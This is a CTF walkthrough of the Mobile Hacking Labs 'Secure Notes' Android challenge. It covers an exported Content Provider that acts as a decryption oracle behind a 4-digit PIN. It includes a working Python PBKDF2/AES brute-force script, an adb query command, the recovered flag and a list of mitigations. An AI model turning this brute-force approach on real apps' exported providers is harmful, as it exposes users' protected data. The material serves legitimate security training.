---
title: "Secure Notes - Mobile Hacking Labs (Exported Content Provider → PIN Brute-force)"
published: 2026-01-20
description: "A full walkthrough of the Mobile Hacking Labs Secure Notes challenge: an exported Content Provider decrypts a stored secret with a 4-digit PIN taken from the query selection, so any app can brute-force the PIN offline (the salt/IV/ciphertext ship in the APK) and read the secret."
image: "/img/certs/mhl/secure-notes.jpg"
tags: [android, mobile-hacking-lab, mhl, content-provider, exported-components, brute-force, pbkdf2, aes, reverse-engineering]
category: "mobile"
chain: ["Exported content provider", "PIN-gated decrypt", "Offline PIN brute-force", "Secret recovered"]
draft: false
---

## The challenge

Secure Notes is a Mobile Hacking Labs challenge about **Content Providers**. The target app is `com.mobilehackinglab.securenotes`, and the goal is to recover a secret the app guards behind a PIN. The lesson is a classic one: a Content Provider is an IPC surface, and if it is exported without a permission, "who is allowed to ask" is nobody - everyone can.

My checklist for any provider is three questions: what is its **URI** (authority), is it **`exported=true`**, and what does its `query()` actually **implement**? All three line up badly here.

Tools: **jadx-gui** for the static review, **adb** to query the provider, and **Python** for the brute-force.

## Reading the manifest in jadx-gui

Open the APK in **jadx-gui**. `SecretDataProvider` is exported with **no permission**:

```xml
<provider
    android:name="com.mobilehackinglab.securenotes.SecretDataProvider"
    android:enabled="true"
    android:exported="true"
    android:authorities="com.mobilehackinglab.securenotes.secretprovider"/>
```

So any app can query `content://com.mobilehackinglab.securenotes.secretprovider`. The only question left is what `query()` does with our input.

## Reading the provider

`query()` expects a `selection` of the form `pin=XXXX`, formats it to 4 digits, and decrypts a stored secret with it - returning the plaintext in the cursor if decryption succeeds:

```java
public Cursor query(Uri uri, String[] projection, String selection, String[] selectionArgs, String sortOrder) {
    if (selection == null || !selection.startsWith("pin=")) return null;
    String pin = selection.removePrefix("pin=");
    String str = String.format("%04d", Integer.parseInt(pin));   // 4-digit PIN
    String secret = decryptSecret(str);                          // decrypt with the PIN
    if (secret != null) {
        MatrixCursor c = new MatrixCursor(new String[]{"Secret"});
        c.addRow(new String[]{secret});
        return c;
    }
    return null;
}
```

So the provider is a **decryption oracle gated by a 4-digit PIN** - a keyspace of only 10,000.

## The crypto (all shipped in the APK)

`onCreate()` loads the ciphertext, salt, IV, and iteration count from a bundled `config.properties`, and `decryptSecret()` derives the AES key from the PIN with PBKDF2:

```java
// config.properties (inside the APK)
encryptedSecret=bTjBHijMAVQX+CoyFbDPJXRUSHcTyzGaie3OgVqvK5w=
salt=m2UvPXkvte7fygEeMr0WUg==
iv=L15Je6YfY5owgIckR9R3DQ==
iterationCount=10000
```

```java
// key = PBKDF2WithHmacSHA1(pin, salt, 10000, 256);  cipher = AES/CBC/PKCS5Padding
SecretKeyFactory.getInstance("PBKDF2WithHmacSHA1")
    .generateSecret(new PBEKeySpec(pin.toCharArray(), salt, iterationCount, 256));
```

Because every parameter except the PIN ships in the APK, we do not even need the provider to crack it - we can brute-force all 10,000 PINs **offline**. (The provider itself would also answer each guess, but offline is faster and quieter.)

## The vulnerability

- `SecretDataProvider` is **exported with no permission** - any app can query it.
- It is a **decryption oracle**: feed it `pin=XXXX` and it returns the decrypted secret on a correct PIN.
- The PIN is only **4 digits** (10,000 values), and the salt/IV/ciphertext are bundled in the APK, so the secret is recoverable offline in seconds.

## The brute-force

Replicate the app's exact derivation (PBKDF2-HMAC-SHA1, 10000 iterations, 32-byte key) and try every PIN, keeping the one that decrypts to readable text:

```python
import base64
from Crypto.Cipher import AES
from hashlib import pbkdf2_hmac

encrypted = base64.b64decode("bTjBHijMAVQX+CoyFbDPJXRUSHcTyzGaie3OgVqvK5w=")
salt      = base64.b64decode("m2UvPXkvte7fygEeMr0WUg==")
iv        = base64.b64decode("L15Je6YfY5owgIckR9R3DQ==")

def unpad(d): return d[:-d[-1]]

for i in range(10000):
    pin = f"{i:04d}"
    key = pbkdf2_hmac('sha1', pin.encode(), salt, 10000, 32)
    try:
        dec = unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(encrypted)).decode()
        if dec.startswith("CTF"):
            print(f"[+] PIN {pin} -> {dec}"); break
    except Exception:
        pass
```

```text
[+] PIN 2580 -> CTF{D1d_y0u_gu3ss_1t!1?}
```

The PIN is `2580` and the secret is `CTF{D1d_y0u_gu3ss_1t!1?}`. For completeness, the exported provider returns the same thing straight from `adb` once you know the PIN:

```bash
adb shell content query --uri content://com.mobilehackinglab.securenotes.secretprovider --where "pin=2580"
```

## Mitigations

- **Do not export the provider** (`android:exported="false"`), or guard it with a `signature`-level permission and verify the caller.
- **Do not build a decryption oracle.** A provider that decrypts on request lets anyone brute-force the key input.
- **A 4-digit PIN is not a key.** Derive encryption keys from a strong, user-supplied secret via the Keystore, not a value with 10,000 possibilities.
- **Do not ship the salt/IV/ciphertext in the APK** where an attacker can crack them entirely offline.
